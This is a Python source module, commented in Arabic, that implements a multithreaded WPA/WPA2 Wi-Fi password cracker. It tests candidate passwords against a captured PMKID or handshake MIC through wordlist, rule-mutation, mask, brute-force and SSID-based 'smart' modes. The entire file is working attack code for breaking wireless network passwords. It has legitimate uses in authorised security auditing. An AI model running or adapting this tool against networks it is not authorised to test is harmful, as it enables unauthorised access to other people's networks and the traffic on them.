"""محرّك كسر WPA/WPA2 متعدد الخيوط (PMKID + مصافحة كاملة)."""

from __future__ import annotations

import itertools
import os
import queue
import threading
import time
from concurrent.futures import ThreadPoolExecutor

from . import handshake as hs
from . import utils
from .wordlist import mutate, smart_candidates

BATCH = 256


class Result:
    __slots__ = ("found", "password", "tried", "elapsed", "mode")

    def __init__(self):
        self.found = False
        self.password = None
        self.tried = 0
        self.elapsed = 0.0
        self.mode = ""

    @property
    def rate(self):
        return self.tried / self.elapsed if self.elapsed else 0


class Cracker:
    def __init__(self, handshake, threads=None, progress=True, progress_every=1.0):
        self.hs = handshake
        self.threads = max(1, threads or (os.cpu_count() or 2))
        self.progress = progress
        self.progress_every = progress_every
        self._stop = threading.Event()
        self._lock = threading.Lock()
        self._tried = 0
        self._start = 0.0
        self._password = None
        self._pmkid_mode = bool(handshake.pmkid and not handshake.eapol)

    # ---------------------------------------------------------- تحقق
    def check(self, password):
        if isinstance(password, str):
            raw = password.encode("utf-8")
        else:
            raw = password
        pmk = hs.compute_pmk(raw, self.hs.ssid)
        if self._pmkid_mode:
            calc = hs.compute_pmkid(pmk, self.hs.bssid, self.hs.sta)
            return hs.hmac.compare_digest(calc, self.hs.pmkid)
        return hs.verify_mic(pmk, self.hs)

    def _try_batch(self, batch):
        if self._stop.is_set():
            return
        for cand in batch:
            if self._stop.is_set():
                return
            if self.check(cand):
                with self._lock:
                    if not self._stop.is_set():
                        self._password = cand.decode("utf-8", "replace") \
                            if isinstance(cand, bytes) else cand
                        self._stop.set()
                return
        with self._lock:
            self._tried += len(batch)

    # ---------------------------------------------------------- تقدم
    def _reporter(self):
        while not self._stop.is_set():
            time.sleep(self.progress_every)
            if self._stop.is_set():
                break
            if self.progress:
                with self._lock:
                    tried = self._tried
                elapsed = time.time() - self._start
                print(f"\r  {tried:,} محاولة | "
                      f"{utils.human_rate(tried, elapsed)} | "
                      f"{utils.human_time(elapsed)}   ", end="", flush=True)

    # ---------------------------------------------------------- تشغيل
    def run(self, candidates, mode="dict"):
        res = Result()
        res.mode = mode
        self._start = time.time()
        rep = threading.Thread(target=self._reporter, daemon=True)
        if self.progress:
            rep.start()

        def batches():
            it = iter(candidates)
            while True:
                chunk = list(itertools.islice(it, BATCH))
                if not chunk:
                    return
                yield chunk

        try:
            with ThreadPoolExecutor(max_workers=self.threads) as pool:
                list(pool.map(self._try_batch, batches()))
        except KeyboardInterrupt:
            self._stop.set()
            raise
        finally:
            self._stop.set()
            if self.progress:
                print("\r" + " " * 78 + "\r", end="", flush=True)

        res.elapsed = time.time() - self._start
        res.tried = self._tried
        res.found = self._password is not None
        res.password = self._password
        return res

    # ---------------------------------------------------------- مصادر
    def run_wordlist(self, path, rules=False, limit=None):
        def gen():
            n = 0
            with open(path, "r", encoding="utf-8", errors="ignore") as fh:
                for line in fh:
                    word = line.rstrip("\r\n")
                    if not word:
                        continue
                    if rules:
                        for cand in mutate(word):
                            yield cand
                            n += 1
                            if limit and n >= limit:
                                return
                    else:
                        yield word
                        n += 1
                        if limit and n >= limit:
                            return
        return self.run(gen(), "rules" if rules else "dict")

    def run_mask(self, mask, custom=None):
        custom = custom or {}
        tokens = []
        i = 0
        while i < len(mask):
            ch = mask[i]
            if ch == "?" and i + 1 < len(mask):
                tokens.append(custom.get(mask[i + 1]) or _MASK_SETS.get(mask[i + 1]))
                i += 2
            else:
                tokens.append(ch)
                i += 1
        if any(t is None for t in tokens):
            raise ValueError("قناع غير صالح")
        total = 1
        for t in tokens:
            total *= len(t)
        utils.info(f"فضاء القناع: {total:,} تركيبة")
        return self.run(("".join(p) for p in itertools.product(*tokens)), "mask")

    def run_charset(self, charset, min_len, max_len):
        def gen():
            for length in range(min_len, max_len + 1):
                for p in itertools.product(charset, repeat=length):
                    yield "".join(p)
        return self.run(gen(), "brute")

    def run_smart(self, ssid=None, extra=()):
        return self.run(smart_candidates(ssid or self.hs.ssid_str, extra), "smart")

    def run_list(self, words):
        return self.run(words, "list")


_MASK_SETS = {
    "d": "0123456789",
    "l": "abcdefghijklmnopqrstuvwxyz",
    "u": "ABCDEFGHIJKLMNOPQRSTUVWXYZ",
    "s": " !\"#$%&'()*+,-./:;<=>?@[\\]^_`{|}~",
    "a": "".join(chr(c) for c in range(32, 127)),
    "b": "".join(chr(c) for c in range(256)),
    "h": "0123456789abcdef",
    "H": "0123456789ABCDEF",
}
_MASK_SETS["?"] = "?"
